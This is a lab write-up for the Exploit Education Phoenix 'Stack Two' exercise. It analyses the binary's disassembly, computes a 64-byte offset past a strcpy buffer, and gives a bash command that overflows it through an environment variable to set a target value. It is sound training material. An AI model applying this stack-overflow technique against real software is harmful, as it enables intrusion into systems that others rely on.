# Exploit Education - Phoenix: Stack Two

## Binary Analysis
Disassembling `main` (`objdump -M intel --disassemble=main ./stack-two`) reveals:
1. `getenv("ExploitEducation")` fetches the pointer to the environment variable (`0x4007da` in `.rodata`) and stores it at `[rbp-0x8]`.
2. If the pointer is `NULL`, `errx()` terminates the execution.
3. `changeme` is initialized to `0` at `[rbp-0x10]`.
4. `strcpy()` copies the environment variable content into the buffer starting at `[rbp-0x50]` without bounds checking.
5. `changeme` is compared against the 32-bit target value `0x0d0a090a` (`cmp eax, 0xd0a090a`).

## Offset & Little-Endian Encoding
- **Buffer Offset:** `0x50 - 0x10 = 0x40` (64 bytes).
- **Target Value (`0x0d0a090a`):** Under x86-64 Little-Endian byte ordering, the non-printable control bytes are placed in reverse order: `\x0a\x09\x0a\x0d`.

## Exploitation
```bash
ExploitEducation=$(printf 'A%.0s' {1..64})$'\x0a\x09\x0a\x0d' ./stack-two
```

**Result:** `Well done, you have successfully set changeme to the correct value`
